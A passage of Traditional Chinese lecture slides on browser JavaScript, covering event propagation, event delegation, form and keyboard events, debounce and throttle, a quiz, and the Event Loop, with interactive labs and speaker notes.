const controller = new AbortController();
const { signal } = controller;

window.addEventListener('resize', onResize, { signal });
window.addEventListener('keydown', onKeyDown, { signal });
scrollBox.addEventListener('scroll', onScroll, {
  passive: true,
  signal,
});

// 元件卸載或關閉彈窗時：一行解除全部綁定，杜絕記憶體洩漏！
function destroyPanel() {
  controller.abort();
}
```

</div>
</div>
<div class="callout">
💡 <strong>告別 <code>removeEventListener</code> 陷阱：</strong>過去若綁定箭頭匿名函式或 <code>fn.bind(this)</code>，常因參考不同而解除失敗；使用 <code>{ signal: controller.signal }</code> 即可 100% 安全批量撤銷！
</div>
</div>

<!--
在大型單頁應用程式或動態切換面板的介面中，忘記移除掛載於 window 或 document 上的事件監聽器是最常見的記憶體洩漏 (Memory Leak) 成因。傳統 removeEventListener() 要求傳入與註冊當下完全相同的函式參考與 capture 布林值，一旦使用匿名箭頭函式便無法清理。現代 DOM 規範為 addEventListener() 引入 signal 選項，讓開發者能共用單一 AbortController 實例管理整組生命週期相依的監聽器，銷毀時僅需呼叫 controller.abort() 即可全數解除。此外，針對 wheel、touchstart 與 scroll 等高頻捲動事件設定 passive: true，可讓瀏覽器合成執行緒免等待 JS 執行直接捲動頁面，大幅改善互動延遲 (INP)。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 4.5 事件傳播三階段：Capturing ➔ Target ➔ Bubbling

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### W3C UI Events 三階段傳播路徑

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 186" width="100%" role="img" aria-label="DOM 事件三階段傳播示意圖：左側橘色捕獲下行 window 至 button，底部綠色目標階段，右側藍色冒泡上行回 window" style="max-height:190px;display:block;">
  <rect x="135" y="8" width="190" height="30" rx="6" fill="#f8fafc" stroke="#64748b" stroke-width="1.6"/>
  <text x="230" y="28" text-anchor="middle" font-size="12" font-weight="700" fill="#1e293b">window ➔ document</text>

  <rect x="148" y="54" width="164" height="30" rx="6" fill="#f0fdfa" stroke="#0d9488" stroke-width="1.6"/>
  <text x="230" y="74" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">ul#task-list (祖先)</text>

  <rect x="160" y="100" width="140" height="30" rx="6" fill="#eff6ff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="230" y="120" text-anchor="middle" font-size="12" font-weight="700" fill="#0c4a6e">li.task-item</text>

  <rect x="150" y="146" width="160" height="32" rx="6" fill="#ccfbf1" stroke="#0f766e" stroke-width="2.2"/>
  <text x="230" y="167" text-anchor="middle" font-size="12" font-weight="700" fill="#134e4a">2. Target: button.del</text>

  <path d="M98 22 L98 158" stroke="#d97706" stroke-width="3" fill="none"/>
  <polygon points="98,166 92,154 104,154" fill="#d97706"/>
  <text x="52" y="82" text-anchor="middle" font-size="11.5" font-weight="700" fill="#b45309">1. Capturing</text>
  <text x="52" y="98" text-anchor="middle" font-size="10.5" fill="#92400e">捕獲下行</text>
  <text x="52" y="114" text-anchor="middle" font-size="10" fill="#92400e">(capture: true)</text>

  <path d="M362 162 L362 26" stroke="#2563eb" stroke-width="3" fill="none"/>
  <polygon points="362,18 356,30 368,30" fill="#2563eb"/>
  <text x="410" y="82" text-anchor="middle" font-size="11.5" font-weight="700" fill="#1d4ed8">3. Bubbling</text>
  <text x="410" y="98" text-anchor="middle" font-size="10.5" fill="#1e40af">冒泡上行</text>
  <text x="410" y="114" text-anchor="middle" font-size="10" fill="#1e40af">(預設觸發階段)</text>
</svg>
</div>

</div>
<div class="card">

### 核心屬性與流程控制比較

- **`event.target` vs `event.currentTarget`**：
  - `event.target`：實際觸發事件的最深層起源元素（例如按鈕裡的 `<svg>` 圖示）。
  - `event.currentTarget`：目前正在執行監聽器的掛載元素（例如父層 `<ul>`）。
- **`preventDefault()` vs `stopPropagation()`**：
  - `preventDefault()`：取消瀏覽器預設行為（表單重整、連結跳頁），**不影響**冒泡傳播。
  - `stopPropagation()`：阻斷後續節點接收事件（慎用！會破壞父層委派與全域關閉選單）。
- **不冒泡事件特例**：`focus`、`blur`（請改用會冒泡的 `focusin` / `focusout`）、`scroll`、`mouseenter`。

</div>
</div>
<div class="callout">
⚠️ <strong>切忌濫用 <code>stopPropagation()</code>：</strong>在按鈕上貿然中斷冒泡，將導致祖先層事件委派、點擊外部關閉下拉選單與行為分析工具全部失效。
</div>
</div>

<!--
W3C UI Events 規範定義了單一 DOM 事件在樹狀結構中的三階段分派演算法：第一階段 Capturing 由 window 經 document 向下傳遞至目標之父節點（僅觸發設定 capture: true 之監聽器）；第二階段 Target 於起源節點觸發；第三階段 Bubbling 再由目標沿祖先鏈回傳至 window（addEventListener 預設執行階段）。開發者必須精準區分 event.target（固定指向實際被互動之最內層節點）與 event.currentTarget（隨事件傳播移動，指向當前綁定監聽器之元素），並留意 focus 與 blur 預設不冒泡，需委派焦點事件時應改監聽 focusin 與 focusout。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 4.5 事件委派 (Event Delegation)：動態清單的 `O(1)` 架構

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 為何不在每顆按鈕個別綁監聽器？

- **記憶體與初始化瓶頸**：500 筆資料 × 4 顆按鈕 = 建立 **2,000 個獨立監聽器** (`O(N)`)。
- **動態重繪失效**：以 `replaceChildren()` 更新或新增 `<li>` 後，新節點若未手動重綁即無反應。
- **事件委派優勢**：利用事件冒泡，僅於<strong>穩定靜態父容器</strong>（如 `<ul id="task-list">`）綁定 **1 個**監聽器（時間與記憶體皆為 `O(1)`）。

</div>
<div class="card">

### 穩健事件委派實作範式

```javascript
// 全清單僅 1 個監聽器，無論動態增刪多少任務皆自動運作
taskList.addEventListener('click', (event) => {
  // 1. 即使點擊按鈕內部的 <span> 或 <svg>，closest() 依然準確命中！
  const btn = event.target.closest('button[data-action]');
  if (!btn || !taskList.contains(btn)) return;

  // 2. 向上定位所屬任務列，讀取語意化資料識別碼
  const itemEl = btn.closest('li[data-id]');
  if (!itemEl) return;

  const { id } = itemEl.dataset;
  const { action } = btn.dataset;
  dispatchTaskAction(id, action);
});
```

</div>
</div>
<div class="callout">
🎯 <strong>實務關鍵：</strong>永遠用 <code>event.target.closest('button[data-action]')</code> 而非 <code>event.target.tagName === 'BUTTON'</code>，確保點擊按鈕內嵌圖示或文字標籤時 100% 命中！
</div>
</div>

<!--
事件委派 (Event Delegation) 是建立在事件冒泡機制上最重要的前端設計模式之一。將單一事件監聽器配置於生命週期與清單一致的靜態父容器，能把監聽器數量由 O(N) 縮減至常數 O(1)，徹底省去每次列表重新渲染時的解綁與重綁開銷，也從根本避免分離節點 (Detached DOM Nodes) 的記憶體洩漏。實作上須同時執行兩道邊界防禦：首先呼叫 event.target.closest(selector) 解決點擊按鈕內部子元素（如 icon、badge）導致 event.target 非按鈕本身的問題；其次檢查 taskList.contains(btn)，確保當巢狀結構存在多層委派容器時不會誤捕獲外層祖先的同名按鈕。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 互動實驗室：事件傳遞 (Capturing ➔ Target ➔ Bubbling) 模擬器

<div class="web-lab-stage" id="ch04-event-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn is-active" data-ev-toggle="capture">✅ 啟用 Capture 監聽 (capture: true)</button>
<button type="button" class="web-lab-btn" data-ev-toggle="stop">⬜ 在 Target 呼叫 stopPropagation()</button>
<button type="button" class="web-lab-btn" data-ev-reset>↺ 重置紀錄</button>
<span class="web-lab-badge is-warn">1. Capture</span>
<span class="web-lab-badge">2. Target</span>
<span class="web-lab-badge" style="background:#dbeafe;color:#1e40af;">3. Bubble</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
<h3>嵌套 DOM 階層（點擊任一層觀察傳遞路徑）</h3>
<div class="ev-ring" data-ev-node="grandparent" style="cursor:pointer;">
<div style="font-family:'Fira Code',monospace;font-size:13px;font-weight:700;color:#134e4a;margin-bottom:8px;">div#grandparent <span class="web-lab-badge" style="font-size:11px;">Delegated Listener</span></div>
<div class="ev-ring" data-ev-node="parent" style="cursor:pointer;">
<div style="font-family:'Fira Code',monospace;font-size:13px;font-weight:700;color:#334155;margin-bottom:8px;">section#parent</div>
<div class="ev-ring" data-ev-node="button" style="text-align:center;padding:12px;">
<button type="button" class="web-lab-btn is-active" data-ev-trigger="button" style="font-size:14.5px;padding:8px 16px;">🎯 點擊我觸發事件 (#child-btn)</button>
</div>
</div>
</div>
<div style="font-size:13px;color:#475569;">💡 提示：先點擊按鈕體驗完整三階段，再開啟 <code>stopPropagation()</code> 觀察父層事件委派如何失效！</div>
</div>
<div class="web-lab-panel">
<h3>即時事件傳播與委派紀錄 (Event Log)</h3>
<div class="web-lab-console" data-ev-log style="min-height:178px;max-height:200px;overflow-y:auto;">1. [Capture] div#grandparent
2. [Capture] section#parent
3. [Target]  button#child-btn
4. [Bubble]  section#parent
5. [Bubble]  div#grandparent — closest('button') matched! ✅</div>
<div class="callout" data-ev-summary style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
點擊左側嵌套元件即可逐步動畫演繹（每步 320ms）捕獲下行、目標命中與冒泡上行之完整順序。
</div>
</div>
</div>
</div>

<!--
本模擬器將 W3C UI Events 規範中的事件傳播三階段具象化：當使用者點擊最內層的 button#child-btn 時，事件首先由頂層祖先 div#grandparent 依序向下穿透至 section#parent（Capturing Phase，僅對設定 capture: true 之監聽器觸發），抵達事件起源節點（Target Phase）後，再沿 DOM 父鏈反向回傳至根節點（Bubbling Phase，addEventListener 預設階段）。事件委派正是依賴最後一步冒泡回到 div#grandparent 時呼叫 event.target.closest('button') 命中按鈕；若在 Target 階段開啟 stopPropagation()，冒泡鏈將立即中斷，導致祖先層的委派監聽器與全域分析追蹤器皆無法收到該事件，藉此讓學生深刻體會為何實務上應謹慎使用 stopPropagation()。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 4.5 表單與鍵盤事件實戰：`FormData`、`e.key` 與無障礙互動

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 表單送出 (`submit` + `FormData`) 與 `input` vs `change`

```javascript
taskForm.addEventListener('submit', (event) => {
  event.preventDefault(); // 阻擋預設整頁重整
  // 一次擷取所有具 name 屬性之表單欄位（含多選與檔案）
  const fd = new FormData(event.currentTarget);
  const title = String(fd.get('title') ?? '').trim();
  const tags = fd.getAll('tag');
  if (!title) return;
  addTask({ title, tags });
  event.currentTarget.reset();
});
```

- **`input` 事件**：每次按鍵或貼上**即時觸發**（適合搜尋過濾、字數計數）。
- **`change` 事件**：欄位**失去焦點且值已變更**（或切換 `<select>`／checkbox）才觸發。

</div>
<div class="card">

### 鍵盤導覽 (`e.key`)、分頁與無障礙 Toast 通知

```javascript
// 1. 使用語意化 event.key（全面淘汰過時 event.keyCode！）
tabList.addEventListener('keydown', (e) => {
  if (e.key === 'ArrowRight' || e.key === 'ArrowDown') {
    focusNextTab();
  } else if (e.key === 'Escape') {
    closeActiveOverlay();
  }
});

// 2. 無障礙即時播報 Toast：預先於 HTML 放好 live region
// <div id="toast" role="status" aria-live="polite"></div>
function showToast(msg) {
  toastEl.textContent = msg; // 螢幕報讀器自動於空檔朗讀
}
```

- 中文輸入法組字期間須留意 `event.isComposing`，避免按 Enter 選字時誤送表單！

</div>
</div>
<div class="callout">
♿ <strong>互動無障礙準則：</strong>凡支援滑鼠點擊的功能（分頁、下拉選單、彈窗）一律須相容 <code>Enter</code> / <code>Space</code> / <code>Escape</code> / 方向鍵，並透過 <code>aria-live="polite"</code> 播報非同步狀態回饋。
</div>
</div>

<!--
表單處理與鍵盤互動是商業網頁應用最頻繁的互動介面。監聽表單的 submit 事件（而非送出按鈕的 click 事件）可同時涵蓋點擊按鈕與按 Enter 鍵送出，並自動觸發 HTML5 原生 Constraint Validation（如 required、type="email"）。使用 new FormData(form) 可直接依據各欄位 name 屬性一次打包文字、單選、多選與上傳檔案，無須逐一 querySelector 取值。在鍵盤處理方面，現代瀏覽器標準要求使用可讀且與鍵盤配置對齊的 event.key（如 'Escape'、'Enter'、'ArrowDown'）取代已廢棄的數字 keyCode，同時檢查 event.isComposing 以避免干擾中文或日文 IME 組字流程。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 4.5 元件解耦 `new CustomEvent()` 與高頻節流 (Debounce vs Throttle)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### `new CustomEvent()` 發布-訂閱解耦

```javascript
// 發布端：資料層發布語意事件，不需認識任何 UI 訂閱面板
function notifyChange(action, total) {
  document.dispatchEvent(new CustomEvent('sprint:change', {
    detail: { action, total },
    bubbles: true, // 預設 false，跨層傳遞須顯式啟用
  }));
}

// 訂閱端：各面板獨立監聽，實踐單向資料流
document.addEventListener('sprint:change', (e) => {
  appendLog(`${e.detail.action}（共 ${e.detail.total} 筆）`);
});
```

- 單向資料流：`User Action` ➔ `Immutable State` ➔ `replaceChildren()` + `CustomEvent`。

</div>
<div class="card">

### 高頻事件控管：**Debounce (防抖)** vs **Throttle (節流)**

| 模式 | 觸發策略 | 典型應用場景 |
| :--- | :--- | :--- |
| **Debounce (防抖)** | 連續觸發時重設計時，**停止後滿 `ms`** 才執行最後一次 | 搜尋框自動補全 API、視窗 `resize` 重算 |
| **Throttle (節流)** | 連續觸發期間，**每 `ms` 最多執行一次**固定節奏 | `scroll` 進度條、拖曳座標、射擊冷卻 |

```javascript
// 經典閉包實作 Debounce（停止輸入 300ms 後才查詢 API）
function debounce(fn, ms = 300) {
  let timerId;
  return (...args) => {
    clearTimeout(timerId);
    timerId = setTimeout(() => fn(...args), ms);
  };
}
searchInput.addEventListener('input', debounce(fetchResults, 300));
```

</div>
</div>
<div class="callout">
⚡ <strong>效能直覺：</strong>使用者快速鍵入 10 個字元若未加 Debounce 會連發 10 支 API 請求造成競態覆蓋；套用 300ms Debounce 後僅於停頓時發送 <strong>1 次</strong>精準請求！
</div>
</div>

<!--
本頁涵蓋兩項中大型前端系統不可或缺的架構與效能模式。首先，瀏覽器原生的 CustomEvent 建構式讓無框架的模組化應用程式也能實現零直接耦合的發布-訂閱通訊（透過 event.detail 傳遞不可變資料載荷，取代已棄用的 initCustomEvent）。其次，使用者鍵入搜尋字詞 (input)、捲動長頁面 (scroll) 或拖曳視窗大小 (resize) 時，瀏覽器每秒可觸發數十至上百次事件；若每次事件皆呼叫遠端 API 或重算複雜版面，將造成伺服器過載與掉幀卡頓。透過閉包記憶計時器實作的 Debounce（合併密集事件待冷靜後執行最後一次）與 Throttle（限制固定時間窗內最多執行一次），能精準平衡即時性與系統效能。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 互動實驗室：<code>Debounce</code> vs <code>Throttle</code> 時序脈衝模擬器

<div class="web-lab-stage" id="ch04-debounce-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" id="db-fire-btn">⚡ 模擬快速連續觸發（連點測試！）</button>
  <button type="button" class="web-lab-btn" id="db-burst-btn">🔥 自動連發 8 次 (每 90ms)</button>
  <button type="button" class="web-lab-btn" id="db-reset-btn">↺ 重置計數</button>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel" style="gap:7px;">
  <h3>三條處理軌道即時脈衝對照</h3>
  <div style="font-size:12.5px;font-weight:700;color:#dc2626;">1. Raw 原始事件（每次觸發皆直打 API！）：<span id="db-cnt-raw">0 次</span></div>
  <div class="el-queue-box" id="db-lane-raw" style="min-height:32px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0284c7;">2. Throttle 400ms（固定時間窗最多 1 次，適合 Scroll）：<span id="db-cnt-thr">0 次</span></div>
  <div class="el-queue-box" id="db-lane-thr" style="min-height:32px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0f766e;">3. Debounce 500ms（停頓滿 500ms 才送最後 1 次，適合 Search）：<span id="db-cnt-deb">0 次</span></div>
  <div class="el-queue-box" id="db-lane-deb" style="min-height:32px;"></div>
</div>
<div class="web-lab-panel">
  <h3>時序演算法差異與工程選型</h3>
  <div class="web-lab-console" id="db-lab-console" style="min-height:112px;">// 點擊左側「🔥 自動連發 8 次」觀察三條軌道差距：
// Raw: 立即送出 8 次請求（浪費頻寬 + 競態風險）
// Throttle(400ms): 穩定每 400ms 取樣執行約 2 次
// Debounce(500ms): 連擊期間重置計時器，停頓後只送 1 次!</div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    ⚡ <strong>一眼分清：</strong><code>Debounce</code> =「等你打完字才出發（搜尋欄）」；<code>Throttle</code> =「固定每 N 毫秒抽樣回報一次（捲動進度、拖曳）」。
  </div>
</div>
</div>
</div>

<!--
高頻瀏覽器事件（如 input 鍵入、scroll 捲動、resize 拖曳視窗）是前端常見的效能與後端 API 過載根源。本時序脈衝模擬器提供手動快速連點與自動連發 8 次（間隔 90ms）兩種測試模式，並列呈現三條即時執行軌道：原始監聽器無保護地觸發 8 次請求；Throttle(400ms) 在連發期間依據固定時間節流閥規律取樣；Debounce(500ms) 則於每次新事件到來時清除舊計時器並重新倒數，直到使用者真正停頓滿 500 毫秒才精準發動最後一次查詢，將 8 次爆發請求壓縮為單一乾淨請求。
-->

---
<!-- header: '4.5 事件驅動、表單與效能節流' -->

## 概念核對問答 (CCQ 5)

<div class="ccq-columns">
<div class="ccq-text">

一個任務列表在 `<ul id="list">` 上設定事件委派監聽點擊，按鈕結構為 `<button data-action="del"><svg>...</svg></button>`；同時在搜尋框輸入時要避免每打一字就呼叫遠端 API。下列哪一組敘述<strong>正確</strong>？

- **A.** 點擊按鈕內 `<svg>` 時 `event.target` 是 `<svg>`、`event.currentTarget` 是 `<ul>`，故須用 `closest('button[data-action]')`；搜尋框應套用 **Debounce**。
- **B.** 點擊按鈕內 `<svg>` 時 `event.target` 是 `<ul>`、`event.currentTarget` 是 `<svg>`，故直接比對 `tagName` 即可；搜尋框應套用 **Throttle**。
- **C.** 點擊按鈕內 `<svg>` 時必須在 `<svg>` 呼叫 `stopPropagation()` 讓事件直達 `<ul>`；搜尋框應於每次 `change` 呼叫 `preventDefault()`。
- **D.** 事件委派僅能處理頁面載入時已存在的靜態按鈕，動態新增的 `<button>` 仍須逐顆以 `onclick` 補綁監聽器。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🎯</div>
<strong>CCQ 5</strong><br>
<code>target</code> vs <code>currentTarget</code><br>
<code>closest()</code> 委派<br>
Debounce vs Throttle
</div>
</div>
</div>

<!--
本題同時檢核事件委派的節點語意與高頻事件節流選型。當使用者點中按鈕內嵌的 <svg> 圖示時，事件起源節點 event.target 為 <svg>（而非 <button>），事件向上冒泡至綁定監聽器的父容器 <ul id="list"> 時，event.currentTarget 指向 <ul>；因此必須透過 event.target.closest('button[data-action]') 向上精準定位按鈕元素。另一方面，搜尋框自動補全希望使用者停止打字一段時間（例如 300ms）後才針對完整關鍵字送出一次請求，屬於標準的 Debounce（防抖）應用場景，而非固定節奏持續發送的 Throttle。正確答案為 A。
-->

---
<!-- _class: lead -->
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

# 4.6 非同步 JavaScript、Event Loop、Fetch 與儲存
### Asynchronous JS, Event Loop, Promises, Resilient Fetch & Storage

> 掌握單執行緒非阻塞排程、並行 `async`/`await` 與逾時防禦，打造絕不卡死且離線容錯的現代網頁。

<!--
本節為第四章第六單元（第 42 至 50 頁），完整解析瀏覽器非同步程式設計模型：從單執行緒阻塞風險與回呼地獄切入，深入拆解 Event Loop 中 Microtask 與 Macrotask 的優先權排程並搭配 8 步互動模擬器演練；繼而系統介紹 Promise 狀態機與組合器 (all / allSettled / race / withResolvers)、async/await 避免循序瀑布流之並行範式、現代 fetch() 狀態碼與 AbortSignal.timeout() 工程規範，最後比較四大瀏覽器用戶端儲存機制與資安邊界，並以 CCQ 6 總結測驗。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 4.6 為何需要非同步？單執行緒主執行緒、UI 凍結與回呼地獄

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 單執行緒主執行緒與 UI 凍結風險

- **為何 JS 是單執行緒？** 若多條執行緒同時增刪同一個 DOM 節點，將引發嚴重競態條件與鎖死問題。
- **60 FPS 畫面預算**：每幀僅約 **16.6 ms**（負責 JS 執行 + 樣式計算 + 排版 + 繪製）。
- **同步阻塞災難**：若在主執行緒執行耗時 3 秒的同步網路請求或大型迴圈：
  - 按鈕點擊、捲動、輸入與 CSS 動畫將<strong>全面凍結無回應</strong>！
- **解法**：將網路 I/O、計時器委派給瀏覽器背景執行緒（Web APIs），主執行緒立即釋放保持流暢。

</div>
<div class="card">

### 演進史：從「回呼地獄」走向 `async` / `await`

```javascript
// ❌ 早期 Callback Hell（波動拳縮排、錯誤處理破碎）
fetchUser(id, (err, user) => {
  if (err) return handleError(err);
  fetchTasks(user.id, (err2, tasks) => {
    if (err2) return handleError(err2);
    fetchTips(tasks[0].cat, (err3, tip) => {
      if (err3) return handleError(err3);
      render(user, tasks, tip);
    });
  });
});

// ✅ 現代 async / await（線性可讀、統一 try/catch 捕捉）
const user = await fetchUser(id);
const tasks = await fetchTasks(user.id);
const tip = await fetchTips(tasks[0].cat);
render(user, tasks, tip);
```

</div>
</div>
<div class="callout">
⏱️ <strong>重度 CPU 運算提醒：</strong>非同步 <code>Promise</code> 與 <code>fetch</code> 解決的是 <strong>I/O 等待阻塞</strong>；若涉及影像處理或大型加密等純 CPU 運算，須移交 <strong>Web Worker</strong> 背景執行緒避免卡住畫面。
</div>
</div>

<!--
瀏覽器主執行緒同時承擔 JavaScript 執行、使用者輸入事件回應與 60Hz/120Hz 畫面渲染管線，因此任何耗時超過數十毫秒的同步阻塞操作都會直接造成肉眼可見的掉幀與頁面向使用者無回應（劣化核心網頁指標 INP）。非同步程式設計的核心價值在於「發起 I/O 後立即交還主執行緒控制權，待背景作業完成後再經由事件迴圈喚醒後續邏輯」。過去單純依賴巢狀回呼函式 (Callbacks) 容易形成深層縮排的「回呼地獄 (Callback Hell)」且面臨控制反轉與例外無法跨層 try/catch 的困境，促使 ES6 引入 Promise 與 ES2017 引入 async/await 成為現代標準。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 4.6 Event Loop 架構：Microtask 優先清空 vs Macrotask 與渲染週期

<div class="card-deck">
<div class="two-columns-64">
<div class="card" style="padding:14px 16px;">

### 瀏覽器 Event Loop 單輪排程循環

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 600 222" width="100%" role="img" aria-label="瀏覽器 Event Loop 排程架構圖：Call Stack 清空後優先排空 Microtask Queue，再視情況重繪畫面，最後取出下一筆 Macrotask" style="max-height:226px;display:block;">
  <rect x="12" y="14" width="160" height="84" rx="9" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="92" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">1. Call Stack</text>
  <text x="92" y="60" text-anchor="middle" font-size="11.5" fill="#334155">執行當前同步程式碼</text>
  <text x="92" y="80" text-anchor="middle" font-size="11" fill="#0f766e">執行至堆疊完全清空</text>

  <rect x="214" y="14" width="174" height="84" rx="9" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2.2"/>
  <text x="301" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#5b21b6">2. Microtask Queue</text>
  <text x="301" y="59" text-anchor="middle" font-size="11" fill="#6d28d9">Promise.then / await</text>
  <text x="301" y="77" text-anchor="middle" font-size="11" font-weight="700" fill="#5b21b6">⚡ 全部清空 (Checkpoint)</text>

  <rect x="430" y="14" width="158" height="84" rx="9" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="509" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#0c4a6e">3. Render Tick</text>
  <text x="509" y="59" text-anchor="middle" font-size="11" fill="#0369a1">rAF ➔ Style ➔ Layout</text>
  <text x="509" y="77" text-anchor="middle" font-size="11" fill="#0369a1">➔ Paint (約每 16.6ms)</text>

  <rect x="190" y="136" width="222" height="72" rx="9" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="301" y="159" text-anchor="middle" font-size="13" font-weight="700" fill="#92400e">4. Macrotask Queue (Task)</text>
  <text x="301" y="179" text-anchor="middle" font-size="11" fill="#78350f">setTimeout / UI Event / fetch 回呼</text>
  <text x="301" y="197" text-anchor="middle" font-size="11" font-weight="700" fill="#b45309">⏱️ 每輪僅取 1 筆回 Call Stack</text>

  <g stroke="#334155" stroke-width="2.2" fill="none">
    <path d="M172 56 L210 56"/>
    <path d="M388 56 L426 56"/>
    <path d="M509 98 L509 172 L416 172"/>
    <path d="M190 172 L92 172 L92 102"/>
  </g>
  <polygon points="212,56 204,51 204,61" fill="#334155"/>
  <polygon points="428,56 420,51 420,61" fill="#334155"/>
  <polygon points="414,172 422,167 422,177" fill="#334155"/>
  <polygon points="92,100 87,108 97,108" fill="#334155"/>
</svg>
</div>

</div>
<div class="card">

### 兩大佇列分類與黃金優先順序

| 佇列層級 | 代表 API | 清空策略 |
| :--- | :--- | :--- |
| **Microtask (微任務)** | `Promise.then/catch`、`await` 後續、`queueMicrotask()`、`MutationObserver` | Call Stack 清空後**立即全部排空** |
| **Macrotask (宏任務)** | `setTimeout`、`setInterval`、滑鼠點擊、網路事件 | 每次迴圈**僅取出 1 筆**執行 |

- **必背順序**：`Sync 同步` ➔ `全部 Microtasks` ➔ `必要時 Render` ➔ `下一筆 Macrotask`。
- ⚠️ 切忌撰寫無窮遞迴 Microtask，否則永遠無法進入 Render 導致頁面徹底卡死！

</div>
</div>
<div class="callout">
💡 <strong>為什麼 <code>setTimeout(fn, 0)</code> 不等於立刻執行？</strong><code>0ms</code> 只是最短排入 Macrotask 佇列的時間，仍必須排在所有同步程式與全部 Microtask 之後！
</div>
</div>

<!--
HTML Living Standard 規範的 Event Loop 排程演算法決定了瀏覽器所有非同步程式的精確執行順序。每一輪迴圈執行一筆 Macrotask（包含初始腳本載入、計時器回呼或使用者點擊事件），待該 Macrotask 使 Call Stack 完全清空的瞬間，引擎立即觸發 Microtask Checkpoint：持續取出並執行 Microtask Queue 中的所有任務（包含執行期間新排入的微任務），直到微任務佇列徹底歸零。接著瀏覽器視螢幕刷新週期決定是否執行 requestAnimationFrame 與版面重繪，最後才進入下一輪取出下一個 Macrotask。這正是為何 Promise 回呼恆先於 setTimeout(0) 執行之根本原因。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 互動實驗室：Event Loop 步進視覺化 (Call Stack / Microtask / Macrotask)

<div class="web-lab-stage" id="ch04-loop-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn is-active" data-el-action="step">▶ 下一步 (Step)</button>
<button type="button" class="web-lab-btn" data-el-action="auto">⏩ 自動播放 (Auto)</button>
<button type="button" class="web-lab-btn" data-el-action="reset">↺ 重置 (Reset)</button>
<span class="web-lab-badge" data-el-step-badge>Step 0 / 8</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
<h3>程式碼步進追蹤（為何輸出 <code>1 ➔ 4 ➔ 3 ➔ 2</code>？）</h3>
<div style="display:flex;flex-direction:column;gap:4px;background:#f8fafc;border:1px solid #cbd5e1;border-radius:8px;padding:8px;">
<div class="el-code-line" data-el-line="1">1  console.log('1: sync start');</div>
<div class="el-code-line" data-el-line="2">2  setTimeout(() =&gt; log('2: macrotask'), 0);</div>
<div class="el-code-line" data-el-line="3">3  Promise.resolve().then(() =&gt; log('3: microtask'));</div>
<div class="el-code-line" data-el-line="4">4  console.log('4: sync end');</div>
<div class="el-code-line" data-el-line="5" style="color:#64748b;">5  // 同步結束 ➔ 清空 Microtask ➔ 執行 Macrotask</div>
</div>
<div class="callout" data-el-explain style="font-size:14px;padding:10px 12px;margin-top:auto;">
準備執行全域腳本 <code>main()</code>。點擊「▶ 下一步」觀察為何 <code>Promise</code> 微任務永遠比 <code>setTimeout(..., 0)</code> 更早執行！
</div>
</div>
<div class="web-lab-panel" style="gap:6px;">
<div style="font-size:13px;font-weight:700;color:#134e4a;">📚 Call Stack（同步呼叫堆疊）</div>
<div class="el-queue-box" data-el-stack><span class="el-chip">main()</span></div>
<div style="font-size:13px;font-weight:700;color:#6d28d9;">⚡ Microtask Queue（<code>Promise.then</code>，優先清空）</div>
<div class="el-queue-box" data-el-micro><span style="font-size:12.5px;color:#94a3b8;">(空)</span></div>
<div style="font-size:13px;font-weight:700;color:#b45309;">⏱️ Macrotask Queue（<code>setTimeout</code>，每輪取一）</div>
<div class="el-queue-box" data-el-macro><span style="font-size:12.5px;color:#94a3b8;">(空)</span></div>
<div style="font-size:13px;font-weight:700;color:#0f172a;">🖥️ Console Output</div>
<div class="web-lab-console" data-el-console style="min-height:68px;">// (尚無輸出)</div>
</div>
</div>
</div>

<!--
本步進視覺化工具透過 8 個離散狀態完整拆解瀏覽器事件迴圈 (Event Loop) 的單輪排程演算法。執行順序之所以固定為 1 ➔ 4 ➔ 3 ➔ 2 而非程式碼的字面順序，源於 HTML Living Standard 對 Task 與 Microtask Checkpoint 的嚴格規範：(1) 同步腳本作為初始 Macrotask 在 Call Stack 上不受中斷地執行完畢（輸出 1 與 4），期間將 setTimeout 回呼委派至計時器 API 並落入 Macrotask Queue，將已決議的 Promise.then 回呼排入 Microtask Queue；(2) 當 Call Stack 歸零時，引擎立刻觸發 Microtask Checkpoint，將 Microtask Queue 內所有任務（包含執行過程中動態新增的微任務）全部排空（輸出 3）；(3) 直到微任務佇列完全淨空並完成必要之畫面重繪後，Event Loop 才自 Macrotask Queue 取出下一筆計時器回呼執行（輸出 2）。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

